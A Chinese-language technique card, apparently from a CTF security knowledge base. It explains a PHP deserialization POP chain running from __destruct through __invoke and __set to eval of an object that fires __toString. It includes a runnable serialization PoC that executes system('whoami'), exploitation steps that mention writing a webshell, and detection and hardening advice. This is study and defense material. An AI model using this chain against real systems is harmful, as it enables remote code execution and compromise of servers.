---
id: web-php-deserialization-destruct-invoke-set-dynamic-method-eval-object-tostring
title: PHP POP 链：__destruct 调属性函数触发 __invoke，赋值触发 __set 把可控值当方法名，eval(对象) 经 __toString 执行代码
type: scenario
domain: web
path: web/php/deserialization
technique: php-pop-dynamic-method-name-eval-object-tostring
tags:
- php
- deserialization
- pop-chain
- magic-method
- eval
- tostring
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1157
  verified_at: '2026-12-13T13:09:02+08:00'
  notes: 已对照原文核对源码与对象图；按代码语义修正原文构造脚本的方法名放置错误（__set 用被赋的值作方法名），卡片 PoC 为可执行版本；原文无执行截图，confidence medium 合理
url: /docs/web/php/deserialization/web-php-deserialization-destruct-invoke-set-dynamic-method-eval-object-tostring/
draft: false
kb_aliases:
- __set 用值当方法名
- eval 对象触发 __toString
- eval($obj) 执行 __toString 返回值
- __destruct __invoke __set POP 链
- 变量方法名跳板
- payl0ad 属性非零绕过
---

## 一句话结论

当反序列化后的类集合存在 `__destruct → check() → $this->what()`（触发 `__invoke`）→ 给未定义属性赋值（触发 `__set`）→ `$this->$b($this->sec)`（把被赋的**值**当方法名）→ `eval($str)` 且 `$str` 可以是带 `__toString` 的对象这条通路时，把链尾对象传入 eval：PHP 会先调用其 `__toString()` 取字符串再执行，从而把 `eval(对象)` 变成任意代码执行。

## 原理

- **魔术方法由语言动作触发**：对象销毁 → `__destruct`；对象当函数调用 `$a()` → `__invoke`；给未定义/不可见属性赋值 → `__set($name, $value)`；对象在字符串上下文（echo、eval 等）→ `__toString`。
- **链首的守卫**：`__destruct` 里 `check()` 先判断 `$this->payl0ad === 0` 才 die，把该属性设成非 0（如字符串 `'1'`）即可继续；随后 `$a = $this->what; $a();` 把可调用属性当函数执行，指向下一个对象即触发其 `__invoke`。
- **`__invoke` 制造赋值**：`$this->a->payload = $this->payl0ad;` 对目标对象的未定义属性 `payload` 赋值。目标类没有 `payload` 属性，故触发 `__set('payload', <值>)`。
- **关键一跳：值即方法名**：`__set($a, $b)` 的方法体是 `$this->$b($this->sec);`——用的是第二个参数（被赋的**值**）作为方法名，而不是属性名。因此构造时要把 `__invoke` 所在对象的待赋值属性设为字符串 `"dangerous"`，让 `__set` 调到目标类自己的 `dangerous()`；属性名 `payload` 只是触发入口，不参与选择方法。
- **链尾：eval 的对象参数**：`dangerous($whaattt)` 调 `$whaattt->evvval($this->sec)`，`evvval($str)` 里 `eval($str)`。把 `$str` 构造成带 `__toString()` 的对象时，eval 需要字符串，PHP 自动调用 `__toString()` 取得其返回值（如 `"system('whoami');"`），再对返回值求值——代码因此执行。
- 为什么成立：整条链没有任何业务主动调用，全部由“属性的运行时类型由攻击者决定”驱动；两个容易被忽略的语言行为——`__set` 的第二个参数可控、eval 会把对象转字符串——正好把两条看似断开的边接上。

## 触发条件

- 存在 `unserialize` 用户输入入口，且链上类均可用（无类名白名单/签名）。
- `__destruct` 或 `__wakeup` 会自动触发，且守卫条件可通过属性值满足（如 `payl0ad !== 0`）。
- 链上有“对未定义属性赋值”与“把参数当值调用”的魔术方法；`eval` 的实参可由攻击者控制为对象。
- 目标 PHP 版本对 eval 的对象参数按字符串转换（会调用 `__toString`），属性可见性/序列化名需与类定义匹配。

## 利用步骤

1. 审计所有类的魔术方法，标注每个方法内部的语言动作（销毁、函数调用、属性赋值、字符串化）。
2. 从入口 `__destruct` 正向串链：非零守卫 → `$this->what()` → `__invoke` → 未定义属性赋值 → `__set` 的 `$this->$b()` → 目标方法 → `eval($str)`。
3. 构造对象图：入口对象 `payl0ad='1'`、`what=下一跳对象`；`__invoke` 对象的待赋值属性填目标方法名（如 `dangerous`），其属性指向 `__set` 对象；`__set` 对象的受控属性指向带 `evvval` 的类；链尾 `__toString` 对象把要执行的 PHP 代码放进返回属性。
4. 本地 `serialize()` 后提交；先放 `phpinfo()` 或 `system('id')` 验证，再换成读文件/写 WebShell。
5. 注意 PHP 版本与属性可见性：private/protected 属性的序列化键需带 `\0类名\0`/`\0*\0` 前缀；`__construct` 不会在反序列化时执行，属性以序列化串为准。

## PoC

```php
<?php
class C0 {                      // 入口：__destruct
    private $payl0ad = '1';     // 非零，绕过 ===0 守卫
    protected $what;            // 实现 __invoke 的对象
    public function __construct() { $this->what = new C1(); }
    public function __destruct() { if ($this->payl0ad === 0) die('no'); $a = $this->what; $a(); }
}
class C1 {                      // __invoke：给未定义属性赋值
    public $payl0ad = 'dangerous';   // 注意：要赋的“值”就是目标方法名
    public $a;
    public function __construct() { $this->a = new C2(); }
    public function __invoke() { $this->a->payload = $this->payl0ad; }
}
class C2 {                      // __set：值当方法名
    private $sec;               // 传给 dangerous() 的参数对象
    public function __construct() { $this->sec = new C3(); }
    public function __set($a, $b) { $this->$b($this->sec); }
    public function dangerous($x) { $x->evvval($this->sec); }
}
class C3 {                      // 链尾：eval 的对象参数 -> __toString
    public $mystr = "system('whoami');";
    public function evvval($str) { eval($str); }   // eval(对象) 触发 __toString
    public function __tostring() { return $this->mystr; }
}
echo urlencode(serialize(new C0()));
```

说明：目标类名/属性名需按实际源码替换；`__set` 触发时传入的值必须是目标类上真实存在的方法名。

## 变体与关联

- 变体：`__set` 中 `$this->$b(...)` 也可换成 `call_user_func($b, ...)`、`$$b()` 等动态调用形式；被赋值属性名无关紧要，值决定跳转目标。
- 变体：eval 的对象参数适用于任意带 `__toString` 的内置/自定义类（如 `Error`/`Exception`），见 [[web-php-deserialization-error-exception-tostring-hash-bypass]] 中 `eval($obj)` 触发 `__toString` 的同构用法。
- 关联：[[web-php-deserialization-destruct-tostring-set-invoke-pop-system]]（`__set` 把值当函数调用的相邻链式）；[[web-php-deserialization-destruct-set-tostring-get-isset-call-invoke-eval]]（`__destruct/__set/__toString/__invoke` 六跳链）。
- 边界：入口有类名白名单、`unserialize` 前签名、`eval` 被替换为 `assert`（PHP7 后行为变化）或对象不能进入 eval（实现有差异）时失效；属性可见性不匹配会导致链断。

## 检测与防御

- 检测：请求参数出现 URL 编码/Base64 的 `O:` 序列化串；解码后含 `__destruct`、`__invoke`、`__set`、`eval` 等类与属性名；业务日志出现反序列化异常与意外命令执行。
- 防御：禁止对不可信输入 `unserialize`，改用 `json_decode` 等无对象实例化协议；必须反序列化时用 `allowed_classes` 白名单与签名（HMAC）校验；不要在生产环境保留带 `eval`/动态方法调用的魔术方法类。
- 加固：`disable_functions` 无法禁用 eval（语言结构），必须从代码层移除危险 sink；对反序列化入口做参数级审计与告警。
